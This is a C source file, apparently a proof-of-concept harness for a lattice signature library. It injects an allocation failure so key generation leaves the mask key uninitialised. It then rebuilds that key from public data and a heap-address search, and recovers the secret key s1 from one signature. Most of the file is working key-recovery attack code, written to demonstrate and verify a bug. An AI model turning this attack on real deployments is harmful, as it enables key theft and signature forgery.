/* sign-01-14: msig_keygen expands its seed in place, KDF(buf, 3*SEEDBYTES, buf, SEEDBYTES)
 * (sign.c:39), through a void kdf* wrapper that drops the pseudoXOF status (hashkdf.c:8-45).
 * pseudoXOF returns before writing when its (SEEDBYTES + 4)-byte input copy fails
 * (auxfunc.c:486-491), so rho (published in pk) and the mask key K (kept in sk) are whatever the
 * uninitialised stack array buf held (sign.c:26); s1 and s2 still come from the fresh rnd, and
 * msig_keygen returns 0 (sign.c:65). Every mask is y = ExpandMask(K || mu, nonce) (sign.c:103,
 * polyvec.c:199-216), so whoever knows K gets c * s1 = z - y from one signature.
 *
 * Linked with -Wl,--wrap=malloc; when armed, the first (SEEDBYTES + 4)-byte allocation fails.
 * Every run is the first key generation of a fresh process.
 *   calib            faulted key generation; prints a template that writes each word of K as a
 *                    constant, as a word of the published rho plus a fixed delta, or as an offset
 *                    from the heap start (the heap start is the one value rho does not give)
 *   victim T W       faulted key generation with a fresh key and address layout, one signature.
 *                    The attacker reads rho from pk, rebuilds K from template T, and tries heap
 *                    starts PAGE_ALIGN(_end) + 4096 j for W values of j centred on the true one
 *                    (W = 0: every j < 2^18, the kernel's 1 GiB brk range). A candidate is right
 *                    if z - y is short for one of the first 16 attempts (64 without a search); then c * s1 = z - y is
 *                    solved mod q. The secret key and the true heap start are used only to place
 *                    the window and to report the comparison.
 *   control T W      the same attacker against an unfaulted key pair. */
#define _GNU_SOURCE
#include <stdint.h>
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include "params.h"
#include "api.h"
#include "poly.h"
#include "polyvec.h"
#include "packing.h"
#include "hashkdf.h"
#include "drng.h"
#include "SIG_AlgorithmInstance.h"

DRNG_ctx drng_algorithm;
extern char _end[];
void *__real_malloc(size_t);
static int armed, fired;
void *__wrap_malloc(size_t n)
{
    if (armed && !fired && n == SEEDBYTES + 4) { fired = 1; return NULL; }
    return __real_malloc(n);
}

#define Q PARAM_Q
#define N PARAM_N
#define NW (SEEDBYTES / 8)
static int64_t md(int64_t a) { a %= Q; return a < 0 ? a + Q : a; }
static int64_t pw(int64_t b, int64_t e) { int64_t r = 1; b = md(b); while (e) { if (e & 1) r = r * b % Q; b = b * b % Q; e >>= 1; } return r; }
/* Solve d * s_k = r_k in Z_q[x]/(x^N+1) for k < PARAM_L (Gauss-Jordan). Returns 0 if singular. */
static int ring_solve(const int64_t d[N], int64_t r[PARAM_L][N], int64_t s[PARAM_L][N])
{
    static int64_t M[N][N + PARAM_L];
    for (int j = 0; j < N; j++)
        for (int i = 0; i < N; i++) { int k = i - j; M[i][j] = k >= 0 ? md(d[k]) : md(-d[k + N]); }
    for (int i = 0; i < N; i++) for (int k = 0; k < PARAM_L; k++) M[i][N + k] = md(r[k][i]);
    for (int c = 0; c < N; c++) {
        int p = c;
        while (p < N && M[p][c] == 0) p++;
        if (p == N) return 0;
        if (p != c) for (int j = 0; j < N + PARAM_L; j++) { int64_t t = M[p][j]; M[p][j] = M[c][j]; M[c][j] = t; }
        int64_t inv = pw(M[c][c], Q - 2);
        for (int j = c; j < N + PARAM_L; j++) M[c][j] = M[c][j] * inv % Q;
        for (int i = 0; i < N; i++)
            if (i != c && M[i][c]) { int64_t f = M[i][c]; for (int j = c; j < N + PARAM_L; j++) M[i][j] = md(M[i][j] - f * M[c][j]); }
    }
    for (int k = 0; k < PARAM_L; k++) for (int i = 0; i < N; i++) { int64_t v = M[i][N + k]; s[k][i] = v > Q / 2 ? v - Q : v; }
    return 1;
}

static uint64_t heap_start(void)
{
    char line[512];
    uint64_t h = 0;
    FILE *f = fopen("/proc/self/maps", "r");
    while (f && fgets(line, sizeof line, f)) {
        unsigned long lo, hi;
        if (strstr(line, "[heap]") && sscanf(line, "%lx-%lx", &lo, &hi) == 2) { h = lo; break; }
    }
    if (f) fclose(f);
    return h;
}
static uint64_t wd(const uint8_t *p, int i) { uint64_t v; memcpy(&v, p + 8 * i, 8); return v; }
static uint64_t brk_base(void) { return ((uint64_t)(uintptr_t)_end + 4095) & ~4095ull; }

int main(int argc, char **argv)
{
    static uint8_t pk[SIG_PUBLICKEYBYTES], sk[SIG_SECRETKEYBYTES], sig[SIG_BYTES];
    static uint8_t mubuf[CRHBYTES + 32], inbuf[SEEDBYTES + CRHBYTES];
    static int64_t d[N], r[PARAM_L][N], s[PARAM_L][N];
    unsigned long long a, b, sl = SIG_BYTES;
    uint8_t seed[48], m[32];
    const char *mode = argc > 1 ? argv[1] : "calib";
    FILE *f = fopen("/dev/urandom", "rb");
    if (!f || fread(seed, 1, 48, f) != 48 || fread(m, 1, 32, f) != 32) return 7;
    fclose(f);
    init_random_number(&drng_algorithm, seed, 48);

    armed = strcmp(mode, "control") != 0; fired = 0;
    int rc = sig_keygen(pk, &a, sk, &b);
    armed = 0;
    int rs = sig_sign(sk, SIG_SECRETKEYBYTES, m, 32, sig, &sl);
    int rv = sig_verify(pk, SIG_PUBLICKEYBYTES, sig, sl, m, 32);
    uint64_t hs = heap_start();
    const uint8_t *K = sk + SEEDBYTES;

    if (!strcmp(mode, "calib")) {           /* template: c<hex> | r<j>:<delta> | h<offset>, comma-separated */
        int derivable = 1;
        printf("set%d calib: keygen rc=%d failed_allocs=%d sign rc=%d verify=%d template=", PARAMS, rc, fired, rs, rv);
        for (int i = 0; i < NW; i++) {
            uint64_t v = wd(K, i);
            int done = 0;
            for (int j = 0; j < NW && !done; j++) {
                uint64_t x = wd(pk, j);
                int64_t dl = (int64_t)(x - v);
                if (x >> 32 && x >> 40 == v >> 40 && dl > -(1 << 24) && dl < (1 << 24)) {
                    printf("%sr%d:%lld", i ? "," : "", j, (long long)dl); done = 1;
                }
            }
            if (!done && hs && v >= hs && v < hs + (1ull << 30)) { printf("%sh%llx", i ? "," : "", (unsigned long long)(v - hs)); done = 1; }
            if (!done) { printf("%sc%llx", i ? "," : "", (unsigned long long)v); if (v >> 20) derivable = 0; }
        }
        printf(" small_constants_only=%d heap_minus_brk_base=0x%llx\n", derivable, (unsigned long long)(hs - brk_base()));
        return rc != 0 || rs != 0 || rv != 0 || fired != 1;
    }

    /* victim / control: rebuild K from rho and the template */
    char tmpl[1024];
    long W = argc > 3 ? atol(argv[3]) : 4096;
    snprintf(tmpl, sizeof tmpl, "%s", argc > 2 ? argv[2] : "");
    int typ[NW], ref[NW];
    int64_t val[NW];
    char *tok = strtok(tmpl, ",");
    for (int i = 0; i < NW; i++) {
        if (!tok) { printf("bad template\n"); return 2; }
        typ[i] = tok[0];
        if (tok[0] == 'r') { ref[i] = atoi(tok + 1); val[i] = strtoll(strchr(tok, ':') + 1, 0, 10); }
        else val[i] = (int64_t)strtoull(tok + 1, 0, 16);
        tok = strtok(NULL, ",");
    }
    polyvecl z, y; polyveck h; poly c; uint8_t cseed[SEEDBYTES];
    unpack_sig(&z, &h, cseed, sig);
    unpack_c(&c, cseed);
    KDF(mubuf, CRHBYTES, pk, SIG_PUBLICKEYBYTES);                        /* tr = H(pk) */
    memcpy(mubuf + CRHBYTES, m, 32);
    KDF(mubuf, CRHBYTES, mubuf, CRHBYTES + 32);                          /* mu */
    memcpy(inbuf + SEEDBYTES, mubuf, CRHBYTES);
    long jtrue = (long)((hs - brk_base()) / 4096), jlo = W ? jtrue - W / 2 : 0, jhi = W ? jtrue + W / 2 : 1L << 18;
    if (jlo < 0) jlo = 0;
    long tried = 0, jfound = -1;
    int attempt = -1, recovered = 0, uses_heap = 0;
    for (int i = 0; i < NW; i++) uses_heap |= typ[i] == 'h';
    if (!uses_heap) { jlo = 0; jhi = 1; }
    for (long j = jlo; j < jhi && jfound < 0; j++) {
        uint64_t hcand = brk_base() + 4096 * (uint64_t)j;
        for (int i = 0; i < NW; i++) {
            uint64_t v = typ[i] == 'r' ? wd(pk, ref[i]) - (uint64_t)val[i] : typ[i] == 'h' ? hcand + (uint64_t)val[i] : (uint64_t)val[i];
            memcpy(inbuf + 8 * i, &v, 8);
        }
        tried++;
        for (int t = 0; t < (uses_heap ? 16 : 64) && jfound < 0; t++) {
            poly y0;
            uint8_t ib[SEEDBYTES + CRHBYTES + 2], ob[SZBITS * PARAM_N / 8 + 1];
            memcpy(ib, inbuf, SEEDBYTES + CRHBYTES);                     /* first polynomial of attempt t */
            ib[SEEDBYTES + CRHBYTES] = (t * PARAM_L) & 0xff; ib[SEEDBYTES + CRHBYTES + 1] = (t * PARAM_L) >> 8;
            KDF(ob, SZBITS * PARAM_N / 8, ib, SEEDBYTES + CRHBYTES + 2);
            polyz_unpack(&y0, ob);
            int shortv = 1;
            for (int i = 0; i < N && shortv; i++) {
                int64_t e = (int64_t)z.vec[0].coeffs[i] - y0.coeffs[i];
                if (e > BETA1 || e < -BETA1) shortv = 0;
            }
            if (shortv) { jfound = j; attempt = t; }
        }
    }
    if (jfound >= 0) {
        polyvecl_uniform_gamma1(&y, inbuf, attempt * PARAM_L);
        for (int k = 0; k < PARAM_L; k++) for (int i = 0; i < N; i++) r[k][i] = (int64_t)z.vec[k].coeffs[i] - y.vec[k].coeffs[i];
        for (int i = 0; i < N; i++) d[i] = c.coeffs[i];
        if (ring_solve(d, r, s)) {
            uint8_t packed[PARAM_L * POLETA1_SIZE_PACKED];
            int small = 1;
            for (int k = 0; k < PARAM_L && small; k++) {
                poly p;
                for (int i = 0; i < N; i++) { if (s[k][i] < -ETA1 || s[k][i] > ETA1) small = 0; p.coeffs[i] = (int32_t)s[k][i]; }
                if (small) polyeta1_pack(packed + k * POLETA1_SIZE_PACKED, &p);
            }
            recovered = small && !memcmp(packed, sk + 2 * SEEDBYTES + CRHBYTES, sizeof packed);
        }
    }
    printf("set%d %s: keygen rc=%d failed_allocs=%d sign rc=%d verify=%d; K rebuilt from rho%s: %ld candidates, %s (attempt %d); s1 from one signature: %s\n",
           PARAMS, mode, rc, fired, rs, rv, uses_heap ? " and a heap-start search" : "", tried,
           jfound >= 0 ? (!uses_heap ? "found" : jfound == jtrue ? "found at the true heap start" : "found at a WRONG heap start") : "not found",
           attempt, recovered ? "RECOVERED" : "no");
    return 0;
}
